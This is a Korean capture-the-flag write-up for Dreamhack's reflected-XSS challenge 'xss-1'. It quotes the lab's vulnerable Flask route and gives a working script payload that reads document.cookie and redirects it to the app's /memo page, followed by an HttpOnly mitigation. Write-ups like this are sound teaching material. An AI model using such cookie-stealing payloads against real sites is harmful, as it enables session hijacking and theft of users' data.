# [Dreamhack] xss-1
 
| 항목 | 내용 |
|---|---|
| 플랫폼 | Dreamhack Wargame |
| 카테고리 | Web / Reflected XSS |
| 난이도 | Bronze2 |
 
## 문제 분석
<!-- 문제가 뭘 요구하는지 + 주어진 소스의 핵심 쿼리 -->
1. FLAG - 위치 찾기
```python
try:
    FLAG = open("./flag.txt", "r").read()
```
flag는 flag.txt파일을 읽어 그 내용을 FLAG변수에 저장되었다.
```python
if not check_xss(param, {"name": "flag", "value": FLAG.strip()}):
```
/flag에서 flag가 flag라는 이름에, 진짜 플래그 값을 담은 쿠키로 들어가는것을 알 수 있다.

2. check_xss
```python
def check_xss(param, cookie={"name": "name", "value": "value"}):
    url = f"http://127.0.0.1:8000/vuln?param={urllib.parse.quote(param)}"
    return read_url(url, cookie)
```
check_xss가 이 쿠키를 받아서 쿠키 그대로 read_url로 넘긴다.

3. read_url
```python
driver.add_cookie(cookie)
driver.get(url)
```
read_url이 이 쿠키를 박아버리고
/vuln을 방문해버린다.
그럼 이제 /flag에 공격문을 작성해서 /vuln에서 내 스크립트가 실행되게 만든다.
 
## 취약점
<!-- 어디가 왜 취약한지 한 줄 -->
```python
@app.route("/vuln")
def vuln():
    param = request.args.get("param", "")
    return param
```
param에 입력한 값이 그대로 그 페이지에 출력된다면 입력창에 공격문을 주입해서 중요한 데이터를 뽑아낼수 있다.
 
## 풀이 과정
<!-- 실제로 시도한 것 — 삽질 포함! (예: '로 안 돼서 "로 바꿈) -->
웹의 구조를 파악했지만 이제 플래그를 어떻게 뽑아낼수 있을까?
/flag의 입력창에 스크립트를 작성하여 임의의 이용자의 쿠키를 뽑아낼수 있을 것 같다.
/vuln에서 내 스크립트를 실행시켜서 document.cookie로 flag를 읽을 수 있다.
하지만 쿠키는 이용자의 브라우저에서만 보이지 우리는 볼 수 없다.
따라서 브라우저에 하나 더 시키면 된다.
브라우저가 본 쿠키를 내가 볼 수 있는 /memo에 적어줘~
 
## 페이로드
```javascript
<script>location.href = "/memo?memo=" + document.cookie;</script>
```
 
## 원리
<!-- 왜 이게 통했는지, 본인 말로 -->
1. Reflected XSS: /vuln이 입력값을 검증 없이 그대로 HTML로 출력 -> 브라우저가 <script>를 코드로 실행
2. 쿠키 탈취 + 유출 : 스크립트는 로봇 브라우저에서는 돌지만 결과를 나는 못봄 -> document.cookie로 flag를 읽어 /memo 빼돌려야 내가 확인 가능

## 대응 방안
<!-- 어떻게 막나 (예: Prepared Statement / 파라미터 바인딩) -->
- HttpOnly 쿠키 설정을 해놓으면 documnet.cookie로 쿠키를 읽는 것 자체가 제한됨
## 배운 점
<!-- 이 문제에서 얻은 것 -->
- flag가 '페이지'에 존재하는 것이 아니라 '쿠키'에 존재한다는 것을 파악하는게 핵심이였다.
- XSS는 "실행"과 "결과 유출"이 분리돼 있다.
- 외부 서버 없이 /memo 같은 내부 저장소를 유출 통로로도 사용할 수 있다.